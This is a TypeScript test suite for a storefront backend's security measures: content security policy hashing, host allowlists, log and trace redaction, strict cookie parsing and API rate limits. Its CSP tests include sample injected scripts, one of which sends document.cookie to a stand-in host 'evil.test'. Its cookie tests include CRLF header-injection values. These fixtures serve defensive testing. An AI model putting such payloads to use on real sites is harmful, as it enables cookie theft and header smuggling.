import { createHash } from 'node:crypto';
import { readdirSync, readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';

import {
  applyAssetHeaders,
  contentSecurityPolicy,
  CUSTOMER_SESSION_COOKIE,
  CustomerSessionPort,
  inlineScriptHashSources,
  readCookie,
  readCookies,
  REDACTED_HEADER_NAMES,
  redactedObservability,
  redactHeaders,
  redactLogArguments,
  redactText,
  redactUrl,
  releaseGate,
  safeHeaders,
  scriptNonceOf,
} from '@app/storefront-foundation/bff';
import {
  CallLimits,
  D24Reader,
  d24PageLayer,
  RetailPriceReads,
  STOREFRONT_API_MAXIMUM_IN_FLIGHT,
  STOREFRONT_SERVER_ONLY_MARKER,
  StorefrontTokenProvider,
} from '@app/storefront-foundation/d24';
import {
  ContentFacts,
  MarketFacts,
  OwnerRateLimitedError,
  OwnerResponseMismatchError,
  ProductFacts,
} from '@app/storefront-foundation/resolution';
import { StorefrontMarketIdSchema } from '@app/storefront-url-contracts';
import { fakeNetwork, json } from '@app/storefront-foundation/testing';
import type { SeenRequest } from '@app/storefront-foundation/testing';
import { makeStorefrontProblem, StorefrontProblemSchema } from '@app/commerce-storefront-api-contracts/problems';
import { ContentUseSchema } from '@app/content-contracts/use';
import { Deferred, Duration, Effect, Fiber, Layer, Option, Redacted, Result, Schema, Tracer } from 'effect';
import { Digest } from 'effect/crypto';
import { Headers as HttpHeaders } from 'effect/http';
import { describe, expect, it } from 'effect-rstest';
import { TestClock } from 'effect/testing';

import {
  decodeProfile,
  deploymentLayer,
  marketOne,
  profileInput,
  sellerOne,
  sellerTwo,
} from '../support/deployment.ts';
import { getRequest, okOutcome, recordingResolution } from '../support/gate.ts';
import {
  context,
  exampleBody,
  pageLayer,
  productId,
  productRef,
  unitId,
  variantId,
  variantRef,
} from '../support/page.ts';

const isToken = (seen: SeenRequest) => seen.url.pathname.endsWith('/auth/oauth2/token');
const isProduct = (seen: SeenRequest) => seen.url.pathname.endsWith(`/products/${productId}`);
const isContext = (seen: SeenRequest) => seen.url.pathname.endsWith('/context');
const issued = json(200, { access_token: 'token-1', expires_in: 300, token_type: 'Bearer' });
const token = [isToken, issued] as const;
const refusal = (code: 'PRODUCT_DATA_UNAVAILABLE', headers: Readonly<Record<string, string>> = {}) =>
  makeStorefrontProblem({ code }, 'edge-correlation').pipe(
    Effect.flatMap(Schema.encodeEffect(StorefrontProblemSchema)),
    Effect.map((body) => json(body.status, body, headers)),
  );

const calls = (count: number) => Array.from({ length: count }, (_, index) => index);
const sessionOf = (cookie: string) =>
  Effect.flatMap(Effect.service(CustomerSessionPort), (port) => port.read(new Headers({ cookie })));
const readMarket = (selection: { marketId: typeof marketOne; sellingLegalEntityId: typeof sellerOne }) =>
  Effect.flatMap(Effect.service(MarketFacts), (facts) => facts.read({ context: context(), selection }));
const legalEntities = (network: ReturnType<typeof fakeNetwork>) =>
  network.seen.filter(isToken).map((seen) => new URLSearchParams(seen.body).get('legal_entity_id'));

const hashesOf = (html: string) => inlineScriptHashSources(html).pipe(Effect.provide(Digest.layerWebCrypto));

describe('D3: the content security policy and the inline scripts of the framework', () => {
  const nonce = 'abc123';
  const template = [
    '<html><head><script src="/static/js/a.js" async></script>',
    '<script >\n  window._MODERNJS_ROUTE_MANIFEST = {};\n</script>',
    '<script async>(()=>{"use strict";})()</script>',
    '</head><body></body></html>',
  ].join('');

  it.effect('states the exact inline scripts of a build as hash sources, and an external script as none', () =>
    Effect.gen(function* stated() {
      const sources = yield* hashesOf(template);
      expect(sources).toHaveLength(2);
      for (const source of sources) {
        expect(source).toMatch(/^'sha256-[\w+/]{43}='$/u);
      }
      expect(sources).toContain(
        `'sha256-${createHash('sha256').update('\n  window._MODERNJS_ROUTE_MANIFEST = {};\n').digest('base64')}'`,
      );
    }),
  );

  it.effect(
    'a script of another text has another hash, so a script that starts like the framework’s is not allowed',
    () =>
      Effect.gen(function* lookalikes() {
        const allowed = new Set(yield* hashesOf(template));
        const injected =
          '<script>document.currentScript.remove();new Image().src="//evil.test/?c="+document.cookie</script>';
        const lookalike = '<script async>(()=>{"use strict";fetch("//evil.test")})()</script>';
        for (const script of [injected, lookalike, '<script>window._SSR_DATA = {}</script>']) {
          for (const source of yield* hashesOf(script)) {
            expect(allowed.has(source)).toBe(false);
          }
        }
      }),
  );

  it.effect(
    'the policy allows exactly the nonce of the response and the hashes of the build, and never unsafe-inline for scripts',
    () =>
      Effect.gen(function* policyOf() {
        const sources = yield* hashesOf(template);
        const policy = contentSecurityPolicy({ scriptHashes: sources, scriptNonce: nonce });
        expect(policy).toContain(`script-src 'self' 'nonce-${nonce}' ${sources.join(' ')};`);
        expect(policy.split(';').find((part) => part.includes('script-src'))).not.toContain('unsafe-inline');
        expect(policy).not.toContain('unsafe-eval');
        expect(contentSecurityPolicy({ scriptHashes: sources.slice(0, 1) })).toContain(
          `script-src 'self' ${sources[0]};`,
        );
      }),
  );

  it('a nonce is 16 random bytes in a URL-safe spelling', () => {
    expect(scriptNonceOf(new Uint8Array(16).fill(255))).toMatch(/^[\w-]{22}$/u);
  });

  it('assets keep their caching and their validator but lose the framework’s revealing headers', () => {
    const headers = applyAssetHeaders(
      new Headers({
        'cache-control': 'public, max-age=31536000, immutable',
        etag: 'W/"1"',
        'x-modernjs-render': 'server',
        'x-processed-by': 'Modern.js',
      }),
    );
    expect(headers.get('cache-control')).toBe('public, max-age=31536000, immutable');
    expect(headers.get('etag')).toBe('W/"1"');
    expect(headers.get('x-processed-by')).toBeNull();
    expect(headers.get('x-modernjs-render')).toBeNull();
    expect(headers.get('x-content-type-options')).toBe('nosniff');
    expect(headers.get('strict-transport-security')).toContain('max-age=');
  });
});

describe('hardening: HSTS', () => {
  it('includeSubDomains is on by default and can be turned off', () => {
    expect(safeHeaders().get('strict-transport-security')).toBe('max-age=31536000; includeSubDomains');
    expect(safeHeaders({ hstsIncludeSubDomains: false }).get('strict-transport-security')).toBe('max-age=31536000');
  });

  it.effect('also holds for what the gate answers itself', () =>
    Effect.gen(function* gateAnswers() {
      const { layer } = recordingResolution(okOutcome());
      const decision = yield* releaseGate({
        profile: decodeProfile(),
        reads: () => Effect.succeed('VIEW' as const),
        request: getRequest({ method: 'POST' }),
        security: { hstsIncludeSubDomains: false },
      }).pipe(Effect.provide(layer));
      expect(decision.kind === 'ANSWER' && decision.response.headers.get('strict-transport-security')).toBe(
        'max-age=31536000',
      );
    }),
  );
});

describe('D1: the gate checks the host allowlist before it asks anyone', () => {
  it.effect('answers a host the deployment does not approve as an absent address, without any resolution', () =>
    Effect.gen(function* unapproved() {
      const { asked, layer } = recordingResolution(okOutcome());
      for (const host of ['evil.example', 'shop.example.test.evil.example', '']) {
        const decision = yield* releaseGate({
          profile: decodeProfile(),
          reads: () => Effect.succeed('VIEW' as const),
          request: getRequest({ headers: { host } }),
        }).pipe(Effect.provide(layer));
        expect(decision.kind === 'ANSWER' && decision.response.status).toBe(404);
      }
      expect(asked).toEqual([]);
    }),
  );
});

describe('D4: what the logs and traces of the server show of a request', () => {
  const profileId = '77777777-7777-4777-8777-777777777777';

  it('the identifier of a person or an account is withheld from a URL, a catalog id is not', () => {
    expect(redactUrl(`/storefront/v1/retail-profiles/${profileId}/addresses/${profileId}?token=x`)).toBe(
      '/storefront/v1/retail-profiles/:id/addresses/:id?token=[REDACTED]',
    );
    expect(redactUrl(`https://api.example.test/storefront/v1/counterparties/${profileId}/profiles/${profileId}`)).toBe(
      'https://api.example.test/storefront/v1/counterparties/:id/profiles/:id',
    );
    expect(redactUrl(`/storefront/v1/products/${productId}/variants/${variantId}/price`)).toBe(
      `/storefront/v1/products/${productId}/variants/${variantId}/price`,
    );
  });

  it('free text loses a quoted path identifier and every known secret', () => {
    expect(
      redactText(`GET /retail-profiles/${profileId}/payment-terms failed with Bearer sekret-1`, [
        Redacted.make('sekret-1'),
      ]),
    ).toBe('GET /retail-profiles/:id/payment-terms failed with Bearer [REDACTED]');
  });

  it('a backslash inside a credential does not cut it, and an escaped quote still ends it', () => {
    expect(redactText(String.raw`/cs?token=ab\cdef&page=2`, [])).toBe('/cs?token=[REDACTED]&page=2');
    expect(redactText(String.raw`{"url":"/cs?token=abc\"}`, [])).toBe(String.raw`{"url":"/cs?token=[REDACTED]\"}`);
    expect(redactText(String.raw`{"url":"/cs?token=abc\\\"}`, [])).toBe(String.raw`{"url":"/cs?token=[REDACTED]\\\"}`);
  });

  it('the arguments of a framework error log lose Authorization and the rest of a credential, and keep their shape', () => {
    const [message, url, headers, notFound] = redactLogArguments(
      [
        'Server Error - %s, error = Bearer sekret-1',
        `https://shop.example.test/cs?code=abc#frag`,
        {
          accept: 'text/html',
          authorization: 'Bearer sekret-1',
          'ontos-customer-session': 's',
          'x-csrf-token': 'v1.t',
        },
        { isNotFound: true },
      ],
      [Redacted.make('sekret-1')],
    );
    expect(message).toBe('Server Error - %s, error = Bearer [REDACTED]');
    expect(url).toBe('https://shop.example.test/cs?code=[REDACTED]');
    expect(headers).toEqual({
      accept: 'text/html',
      authorization: '[REDACTED]',
      'ontos-customer-session': '[REDACTED]',
      'x-csrf-token': '[REDACTED]',
    });
    expect(notFound).toEqual({ isNotFound: true });
  });

  it('redacts by what a value looks like, not only by the name of its header', () => {
    const [headers] = redactLogArguments(
      [
        {
          accept: 'text/html',
          location: `https://shop.example.test/cs/retail-profiles/${profileId}?token=l`,
          origin: 'https://shop.example.test/?code=zzz',
          referer: `https://shop.example.test/retail-profiles/${profileId}?access_token=abc&page=2#frag`,
          'x-forwarded-for': '203.0.113.7',
          'x-other': 'Bearer minted-by-the-issuer-1 and more',
        },
      ],
      [],
    );
    expect(headers).toEqual({
      accept: 'text/html',
      location: 'https://shop.example.test/cs/retail-profiles/:id?token=[REDACTED]',
      origin: 'https://shop.example.test/?code=[REDACTED]',
      referer: 'https://shop.example.test/retail-profiles/:id?access_token=[REDACTED]&page=2',
      'x-forwarded-for': '203.0.113.7',
      'x-other': 'Bearer [REDACTED] and more',
    });
    expect(redactHeaders([['Referer', 'https://s.example.test/?token=abc']])).toEqual({
      referer: 'https://s.example.test/?token=[REDACTED]',
    });
  });

  it('free text loses a credential in a query and a bearer or basic credential of any issuer', () => {
    expect(redactText('GET /x?token=abc&page=2 and /y?sig=zz failed', [])).toBe(
      'GET /x?token=[REDACTED]&page=2 and /y?sig=[REDACTED] failed',
    );
    expect(redactText('sent Basic dXNlcjpwYXNzd29yZA== then Bearer abc.def-123_456', [])).toBe(
      'sent Basic [REDACTED] then Bearer [REDACTED]',
    );
  });

  it('a secret is withheld from a JSON log line even where JSON escaped it', () => {
    const secret = String.raw`a"b\c-secret`;
    const line = JSON.stringify({ message: `value ${secret} here` });
    expect(line).not.toContain(secret);
    expect(redactText(line, [Redacted.make(secret)])).toBe('{"message":"value [REDACTED] here"}');
  });

  it.effect('a span records the query of its URL without a credential', () =>
    Effect.gen(function* query() {
      const current = yield* Effect.withSpan('read', { kind: 'client' })(
        Effect.gen(function* inside() {
          const one = yield* Effect.currentSpan;
          one.attribute('url.query', 'page=2&access_token=abc');
          return one;
        }),
      );
      expect(current.attributes.get('url.query')).toBe('page=2&access_token=[REDACTED]');
    }).pipe(Effect.provide(redactedObservability([]))),
  );

  it.effect('a span records the URL it was given without the identifier of a person', () =>
    Effect.gen(function* span() {
      const current = yield* Effect.withSpan('read', { kind: 'client' })(
        Effect.gen(function* inside() {
          const one = yield* Effect.currentSpan;
          one.attribute('url.path', `/storefront/v1/retail-profiles/${profileId}/payment-terms`);
          one.attribute('url.full', `https://api.example.test/storefront/v1/retail-profiles/${profileId}?token=t`);
          one.attribute('other', `retail-profiles/${profileId}`);
          return one;
        }),
      );
      expect(current.attributes.get('url.path')).toBe('/storefront/v1/retail-profiles/:id/payment-terms');
      expect(current.attributes.get('url.full')).toBe(
        'https://api.example.test/storefront/v1/retail-profiles/:id?token=[REDACTED]',
      );
      // Only URL attributes are rewritten: another attribute is the caller's own to keep clean.
      expect(current.attributes.get('other')).toBe(`retail-profiles/${profileId}`);
    }).pipe(Effect.provide(redactedObservability([]))),
  );

  it.effect('Effect’s own header redaction list also covers the session and the anti-forgery header', () =>
    Effect.gen(function* names() {
      const stated = yield* Effect.service(HttpHeaders.CurrentRedactedNames);
      for (const name of ['authorization', 'cookie', 'ontos-customer-session', 'x-csrf-token']) {
        expect(stated).toContain(name);
      }
      expect([...REDACTED_HEADER_NAMES]).toContain('ontos-customer-session');
      const traced = yield* Effect.service(Tracer.Tracer);
      expect(traced).toBeDefined();
    }).pipe(Effect.provide(redactedObservability([]))),
  );
});

describe('D5: the server-only marker is in every module of the server-only subpaths', () => {
  const source = fileURLToPath(new URL('../../src/', import.meta.url));
  const modulesOf = (subpath: 'bff' | 'd24') =>
    readdirSync(`${source}${subpath}`)
      .filter((name) => name.endsWith('.ts') && name !== 'server-only.ts')
      .map((name) => [`${subpath}/${name}`, readFileSync(`${source}${subpath}/${name}`, 'utf-8')] as const);

  it('each module imports it for its side effect, so a client build that bundles one carries the marker', () => {
    const modules = [...modulesOf('d24'), ...modulesOf('bff')];
    expect(modules.length).toBeGreaterThan(20);
    const missing = modules
      .filter(([, text]) => !/^import '(?:\.\.\/d24|\.)\/server-only\.ts';$/mu.test(text))
      .map(([name]) => name);
    expect(missing).toEqual([]);
  });

  it('the module of the host subpath that reads the client secret imports it too', () => {
    expect(readFileSync(`${source}host/deployment.ts`, 'utf-8')).toContain("import '../d24/server-only.ts';");
  });

  it('the host barrel, which browser-like code loads for the profile schema, does not pull that module in', () => {
    expect(readFileSync(`${source}host/index.ts`, 'utf-8')).not.toContain("'./deployment.ts'");
  });

  it('the marker file states its own value, and refuses to run where there is a window', () => {
    const text = readFileSync(`${source}d24/server-only.ts`, 'utf-8');
    expect(text).toContain(STOREFRONT_SERVER_ONLY_MARKER);
    expect(text).toContain("'window' in globalThis");
  });
});

describe('D7 and D8: cookies are read as sent', () => {
  it('a cookie sent twice is ambiguous, never the first one', () => {
    expect(readCookie('ontos-session=aaaaaaaaaa; ontos-session=bbbbbbbbbb', 'ontos-session')).toEqual({
      outcome: 'DUPLICATE',
    });
    expect(readCookie('a=1', 'ontos-session')).toEqual({ outcome: 'ABSENT' });
    expect(readCookies('ontos-session=aaaaaaaaaa; ontos-session=bbbbbbbbbb; other=1').has('ontos-session')).toBe(false);
    expect(readCookies('ontos-session=aaaaaaaaaa; ontos-session=bbbbbbbbbb; other=1').has('other')).toBe(true);
  });

  it('a value is not percent-decoded, so an escape cannot become a control character', () => {
    const [read] = [readCookie('ontos-session=abc%0d%0aX-Evil%3A%20y', 'ontos-session')];
    expect(read.outcome === 'PRESENT' && Redacted.value(read.value)).toBe('abc%0d%0aX-Evil%3A%20y');
  });

  it.effect('a session that is not a plain reference is no session at all', () =>
    Effect.gen(function* sessions() {
      for (const cookie of [
        `${CUSTOMER_SESSION_COOKIE}=abc%0d%0aX-Evil%3A%20y`,
        `${CUSTOMER_SESSION_COOKIE}=short`,
        `${CUSTOMER_SESSION_COOKIE}=${'a'.repeat(1025)}`,
        `${CUSTOMER_SESSION_COOKIE}=valid-session-reference; ${CUSTOMER_SESSION_COOKIE}=another-session-ref`,
        `${CUSTOMER_SESSION_COOKIE}="quoted-session-reference"`,
        `${CUSTOMER_SESSION_COOKIE}=ünicode-session-reference`,
      ]) {
        expect(Option.isNone(yield* sessionOf(cookie))).toBe(true);
      }
      expect(Option.isSome(yield* sessionOf(`${CUSTOMER_SESSION_COOKIE}=valid.session_reference-123~+/=`))).toBe(true);
    }).pipe(Effect.provide(CustomerSessionPort.fromCookie)),
  );

  it.effect('a session that is no reference is never sent by the protected read', () =>
    Effect.gen(function* refused() {
      const network = fakeNetwork([token]);
      const base = Layer.merge(network.layer, deploymentLayer(decodeProfile()));
      const tokens = StorefrontTokenProvider.layer.pipe(Layer.provide(base));
      const reader = D24Reader.layer.pipe(Layer.provide(Layer.mergeAll(base, tokens, CallLimits.layer)));
      const layer = Layer.merge(
        RetailPriceReads.layer.pipe(Layer.provide(Layer.merge(base, reader))),
        d24PageLayer(6, 'page-1'),
      );
      const answer = yield* Effect.flatMap(Effect.service(RetailPriceReads), (reads) =>
        reads.read({
          context: context(),
          customerSession: Redacted.make('abc\r\nX-Evil: y'),
          productRef: productRef(),
          profileId: '77777777-7777-4777-8777-777777777777',
          quantity: '2',
          unitId,
          variantRef: variantRef(),
        }),
      ).pipe(Effect.provide(layer));
      expect(answer).toMatchObject({ code: 'CUSTOMER_SESSION_INVALID', outcome: 'SESSION_REFUSED' });
      expect(network.seen).toEqual([]);
    }),
  );
});

describe('D9: a visitor’s Market choice is checked against the owner’s choices first', () => {
  const offered = {
    channel: 'B2C',
    choices: [{ channel: 'B2C', marketId: marketOne, sellingLegalEntityId: sellerOne }],
    status: 'SELECTION_REQUIRED',
  };

  it.effect('answers a seller the owner does not offer as an invalid selection and asks no issuer for it', () =>
    Effect.gen(function* foreign() {
      const network = fakeNetwork([token, [isContext, json(200, offered)]]);
      const answer = yield* readMarket({ marketId: marketOne, sellingLegalEntityId: sellerTwo }).pipe(
        Effect.provide(pageLayer(network)),
      );
      expect(answer).toEqual({ outcome: 'INVALID_SELECTION' });
      expect(legalEntities(network)).toEqual([null]);
      expect(network.seen.filter(isContext)).toHaveLength(1);
    }),
  );

  it.effect('answers a Market of another seller than the one it names as invalid too', () =>
    Effect.gen(function* pair() {
      const network = fakeNetwork([token, [isContext, json(200, offered)]]);
      const otherMarket = Schema.decodeSync(StorefrontMarketIdSchema)('0198c000-0000-7000-8000-0000000000b9');
      const answer = yield* readMarket({ marketId: otherMarket, sellingLegalEntityId: sellerOne }).pipe(
        Effect.provide(pageLayer(network)),
      );
      expect(answer).toEqual({ outcome: 'INVALID_SELECTION' });
    }),
  );

  it.effect('reads for the seller of a choice the owner offers', () =>
    Effect.gen(function* chosen() {
      const network = fakeNetwork([token, [isContext, json(200, offered)]]);
      yield* readMarket({ marketId: marketOne, sellingLegalEntityId: sellerOne }).pipe(
        Effect.provide(pageLayer(network)),
      );
      expect(legalEntities(network)).toEqual([null, sellerOne]);
      const selected = network.seen.findLast(isContext);
      expect(selected?.url.searchParams.get('sellingLegalEntityId')).toBe(sellerOne);
    }),
  );

  it.effect('does not ask the owner for its choices when the selection is the deployment’s own', () =>
    Effect.gen(function* configured() {
      const profile = decodeProfile(
        profileInput({
          d24: {
            apiBaseUrl: 'https://api.example.test/commerce-storefront-api-api',
            channel: 'B2C',
            marketId: marketOne,
            sellingLegalEntityId: sellerOne,
            tokenUrl: 'https://api.example.test/shell-super-app-api/auth/oauth2/token',
          },
        }),
      );
      const network = fakeNetwork([token, [isContext, json(200, offered)]]);
      yield* readMarket({ marketId: marketOne, sellingLegalEntityId: sellerOne }).pipe(
        Effect.provide(pageLayer(network, 8, profile)),
      );
      expect(network.seen.filter(isContext)).toHaveLength(1);
    }),
  );
});

describe('D11: the Content answer is for the subject asked', () => {
  const useKey = 'product-description';
  const otherProductId = '99999999-9999-4999-8999-999999999999';
  const run = (askedProduct: boolean, stated?: { productId: string }) => {
    const { subject: _dropped, ...rest } = exampleBody('contents.product-read', 200);
    const body = stated === undefined ? rest : { ...rest, subject: stated };
    const network = fakeNetwork([token, [(seen) => seen.url.pathname.includes('/contents/'), json(200, body)]]);
    return Effect.flatMap(Effect.service(ContentFacts), (facts) =>
      facts.read({
        context: context(),
        pageUse: Schema.decodeUnknownSync(ContentUseSchema)(
          askedProduct ? { subject: productRef(), useKey } : { useKey },
        ),
        scope: { kind: 'TENANT' },
      }),
    ).pipe(Effect.provide(pageLayer(network)), Effect.result);
  };

  it.effect('refuses the text of another Product, and of a subject where none was asked, as a mismatch', () =>
    Effect.gen(function* subjects() {
      for (const [asked, stated] of [
        [true, { productId: otherProductId }],
        [true, undefined],
        [false, { productId: otherProductId }],
      ] as const) {
        const result = yield* run(asked, stated);
        expect(Result.isFailure(result) && result.failure).toBeInstanceOf(OwnerResponseMismatchError);
      }
    }),
  );

  it.effect('accepts the text of the Product asked', () =>
    Effect.gen(function* same() {
      const accepted = yield* run(true, { productId });
      expect(Result.isSuccess(accepted) && accepted.success).toMatchObject({ outcome: 'DISCLOSED' });
      const none = yield* run(false);
      expect(Result.isSuccess(none) && none.success).toMatchObject({ outcome: 'DISCLOSED' });
    }),
  );
});

const answered = (outage: Response) => {
  const network = fakeNetwork([token, [isProduct, outage]]);
  const { layer } = recordingResolution(okOutcome());
  return releaseGate({
    profile: decodeProfile(),
    reads: ({ context: page }) =>
      Effect.flatMap(Effect.service(ProductFacts), (facts) => facts.read({ context: page, productRef: productRef() })),
    request: getRequest(),
  }).pipe(Effect.provide(Layer.merge(layer, pageLayer(network))));
};

describe('D12: the wait an owner asks for is passed on', () => {
  it.effect('a 503 with a Retry-After the page cannot wait for carries it to the response', () =>
    Effect.gen(function* carried() {
      const decision = yield* answered(yield* refusal('PRODUCT_DATA_UNAVAILABLE', { 'retry-after': '5' }));
      expect(decision.kind === 'ANSWER' && decision.response.status).toBe(503);
      expect(decision.kind === 'ANSWER' && decision.response.headers.get('retry-after')).toBe('5');
    }),
  );

  it.effect('an outage that states no wait states none', () =>
    Effect.gen(function* silent() {
      const decision = yield* answered(yield* refusal('PRODUCT_DATA_UNAVAILABLE'));
      expect(decision.kind === 'ANSWER' && decision.response.status).toBe(503);
      expect(decision.kind === 'ANSWER' && decision.response.headers.get('retry-after')).toBeNull();
    }),
  );
});

describe('hardening: the Storefront API limits are kept in this process', () => {
  it.effect('never has more calls in flight than the API allows', () =>
    Effect.gen(function* inFlight() {
      const limits = yield* CallLimits.pipe(
        Effect.provide(
          CallLimits.layerWith({ inFlight: STOREFRONT_API_MAXIMUM_IN_FLIGHT, rate: { requests: 10_000, seconds: 1 } }),
        ),
      );
      const gate = yield* Deferred.make<boolean>();
      let running = 0;
      let highest = 0;
      const call = Effect.gen(function* one() {
        running += 1;
        highest = Math.max(highest, running);
        yield* Deferred.await(gate);
        running -= 1;
      });
      const fibers = yield* Effect.forEach(calls(STOREFRONT_API_MAXIMUM_IN_FLIGHT * 2), () =>
        Effect.forkChild(limits.limited(call)),
      );
      yield* Effect.yieldNow;
      expect(highest).toBe(STOREFRONT_API_MAXIMUM_IN_FLIGHT);
      yield* Deferred.succeed(gate, true);
      yield* Fiber.joinAll(fibers);
      expect(highest).toBe(STOREFRONT_API_MAXIMUM_IN_FLIGHT);
    }),
  );

  it.effect('takes no token for a call that waits for a slot and is abandoned before it gets one', () =>
    Effect.gen(function* abandoned() {
      const limits = yield* CallLimits.pipe(
        Effect.provide(CallLimits.layerWith({ inFlight: 1, rate: { requests: 3, seconds: 1000 } })),
      );
      const gate = yield* Deferred.make<boolean>();
      const slow = yield* Effect.forkChild(limits.limited(Deferred.await(gate)));
      yield* Effect.yieldNow;
      const queued = yield* Effect.forEach(calls(5), () => Effect.forkChild(limits.limited(Effect.void)));
      yield* Effect.yieldNow;
      yield* Fiber.interruptAll(queued);
      yield* Deferred.succeed(gate, true);
      yield* Fiber.join(slow);
      // One token went to the slow call; the five that were abandoned in the queue took none.
      yield* limits.limited(Effect.void);
      yield* limits.limited(Effect.void);
      expect(yield* limits.limited(Effect.void).pipe(Effect.flip)).toBeInstanceOf(OwnerRateLimitedError);
    }),
  );

  it.effect('refuses the call after the 300th within 5 seconds, with the wait for the next token, and refills', () =>
    Effect.gen(function* bucket() {
      const limits = yield* CallLimits.pipe(Effect.provide(CallLimits.layer));
      for (let made = 0; made < 300; made += 1) {
        yield* limits.limited(Effect.void);
      }
      const refused = yield* limits.limited(Effect.void).pipe(Effect.flip);
      expect(refused).toBeInstanceOf(OwnerRateLimitedError);
      expect(refused).toMatchObject({ retryAfterSeconds: 1 });
      yield* TestClock.adjust(Duration.seconds(5));
      for (let made = 0; made < 300; made += 1) {
        yield* limits.limited(Effect.void);
      }
      expect(yield* limits.limited(Effect.void).pipe(Effect.flip)).toBeInstanceOf(OwnerRateLimitedError);
    }),
  );

  it.effect('the reader makes no 301st call: the visitor is answered a rate limit and the API is spared', () =>
    Effect.gen(function* reader() {
      const network = fakeNetwork([
        token,
        [isProduct, json(200, exampleBody('products.detail', 200, { locale: 'cs-CZ' }))],
      ]);
      const layer = pageLayer(network, 400);
      const outcomes = yield* Effect.forEach(
        calls(302),
        () =>
          Effect.flatMap(Effect.service(ProductFacts), (facts) =>
            facts.read({ context: context(), productRef: productRef() }),
          ).pipe(Effect.result),
        { concurrency: 1 },
      ).pipe(Effect.provide(layer));
      expect(network.seen.filter(isProduct)).toHaveLength(300);
      expect(outcomes.filter((outcome) => Result.isFailure(outcome))).toHaveLength(2);
    }),
  );
});
